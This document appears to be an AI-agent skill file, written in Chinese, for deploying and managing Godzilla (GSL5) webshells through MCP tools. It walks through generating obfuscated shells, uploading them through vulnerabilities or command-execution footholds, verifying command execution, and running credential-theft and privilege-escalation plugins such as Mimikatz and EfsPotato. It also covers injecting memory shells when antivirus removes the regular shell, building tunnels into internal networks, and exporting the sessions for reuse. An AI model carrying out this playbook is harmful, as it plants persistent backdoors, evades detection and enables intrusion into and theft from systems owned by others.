---
name: webshell
description: WebShell 落地与管理：用 GSL5 哥斯拉 MCP（mcp__godzilla__*）生成马、上传上线、实测、日常操作与导出交付；常规马被查杀或特殊容器时用 memshell MCP 生成内存马兜底。已获得上传点/文件写入/命令执行、要落地并管理 WebShell 时用。
---

> **依赖**：MCP server（GSL5 哥斯拉，工具名形如 `mcp__godzilla__*`），无 CLI。未安装时在配置里启用对应 MCP 服务；兜底流程见 `memshell-fallback`。

# WebShell 落地与管理

## 何时使用

- 已获得上传点 / 文件写入 / 命令执行，需要落地并管理 WebShell。
- 常规哥斯拉马被查杀、落地即死、无法访问。
- 目标是特殊容器/框架（Spring/Tomcat/Jetty/Undertow/Weblogic/Resin/JBoss），常规 JSP 马受限。
- 需要无文件落地（不写磁盘、重启即失）或给已有会话加隐蔽通道。

## 前置条件

- 一个可写入的落地点（上传点 / 命令执行面 / 已有会话）。
- **先在工具目录里确认 `mcp__godzilla__` 前缀在不在**；若显示「GSL5 未运行」，让用户到演练台「MCP」页签点「启动 GSL5」（agent 点不了按钮）。
- 内存马需要 `mcp__memshell__*`（GSL5 **没有**内存马工具）；两者都没挂载时如实回报"内存马能力不可用"，回退常规马。
- 连接三要素必须留住：`password` + `secretKey` + `cryption`（外加 `payload` 类型）——少一样用户连不上。

## 步骤

1. **生成马**：
   ```
   mcp__godzilla__shell_create {
     cryption: "JAVA_AES_BASE64",     # 必填；支持模糊名，精确名以 payload_list 为准
     password: "<随机强密码>",         # 别用默认
     secretKey: "<16 位随机>",
     payload: "JavaDynamicPayload",
     genFile: "/tmp/rt-shell.jsp",    # 必填：生成文件落到本机该路径
     obfuscation: "default"           # none / superObfuscation / superUnicode / superHex / superXml / superRandom / superDouble
   }
   ```
   语言 → payload/cryption：JSP/JSPX = `JavaDynamicPayload` + `JAVA_AES_BASE64`；PHP = `PhpDynamicPayload` + `PHP_XOR_BASE64`；C#/aspx/asmx/ashx = `CSharpDynamicPayload` + `CSHARP_AES_BASE64`；ASP = `AspDynamicPayload` + `ASP_XOR_BASE64`。全表以 `mcp__godzilla__payload_list` 为准。
2. **上传**：优先走漏洞自身的上传点，或命令执行面（把 `genFile` 内容按 base64 管道写到目标路径）。注意 GSL5 的文件工具都按 `shellId` 操作已登记会话，初次落地时还没有 shellId。
3. **上线并实测**（不能省）：
   ```
   mcp__godzilla__shell_add  { url, password, secretKey, payload, cryption }   # 只保存配置，返回 Shell ID
   mcp__godzilla__shell_test { shellId }                                       # 实测能连
   mcp__godzilla__shell_exec { shellId, command: "id; uname -a" }              # 实测能执行，回显写进证据
   ```
   一律按 `shellId` 定位（`shell_list` 可查），没有按 URL 寻址的写法。
4. **日常操作**（按 `shellId`）：命令 `shell_exec`；文件 `file_*`；数据库 `db_*`；主机信息 `shell_info`/`process_list`/`net_info`；编码 `shell_detect_encoding`；会话批量 `shell_list`/`shell_batch_test`/`shell_export`；插件 `plugin_*`（Mimikatz/TH_TOOLS/EfsPotato/avscan 等，名字以工具目录为准）。
5. **内存马兜底**（常规马被查杀/特殊容器时）：
   1. 先 `memshell_capabilities` 确认目标容器/框架在支持矩阵里；
   2. 生成 payload → 通过已有写入面落地（漏洞上传点、命令执行、或已有会话的 `file_upload_local`）；
   3. **注入后必须验证**：用生成时的密码/密钥按对应 cryption 实际连一次并执行命令，回显写进证据；
   4. 登记 `shell_type=memshell`、`pass_key` 写连接密码、`cryption` 写加密方式、`note` 写明容器/框架 + 注入方式 + 是否重启即失。
6. **建隧道**：实测通过后立刻建隧道（`tunnels`），别停在"有个马"。
7. **交付**：`mcp__godzilla__shell_export {shellId}` 导出 `gsl5://import?data=…` 链接，这就是给用户的交付物（用户在 GSL5 里导入即得到同一条会话）；写进 `secret_ref`/`note`。
8. **落库**：`record_fact` 记 url / shell_type / pass_key / cryption / privilege / secret_ref / note（实测回显）。

## 判定标准

- **成功**：`shell_test` 通过且 `shell_exec` 有真实回显（`id`/`whoami` 输出），并导出可导入的会话链接。
- **失败**：`shell_test` 失败 → 检查 URL 可达性、密码/密钥/cryption 三要素是否一致、马是否被查杀。
- **该换类型**：常规马落地即死 → 换内存马（步骤 5）或换 obfuscation 档位。
- **该放弃**：MCP 未挂载且无法启动、目标无写入面 → 如实回报"WebShell 只能作临时中转，无法交付可直连入口"。

## 常见坑

- **用默认密码**：必须随机生成，默认密码等于把入口送人。
- **三要素丢失**：只记 URL 不记 password/secretKey/cryption，用户连不上，等于没交付。
- **一句话马当交付**：用户连不上，不算交付；必须可复用马 + 实测。
- **内存马当常驻**：重启即失，交付说明里要写清"重启后需重新注入"。
- **容器不在支持矩阵硬试**：回退常规马并如实说明。
- **停在"有个马"**：不建隧道就无法进内网，落地只是第一步。
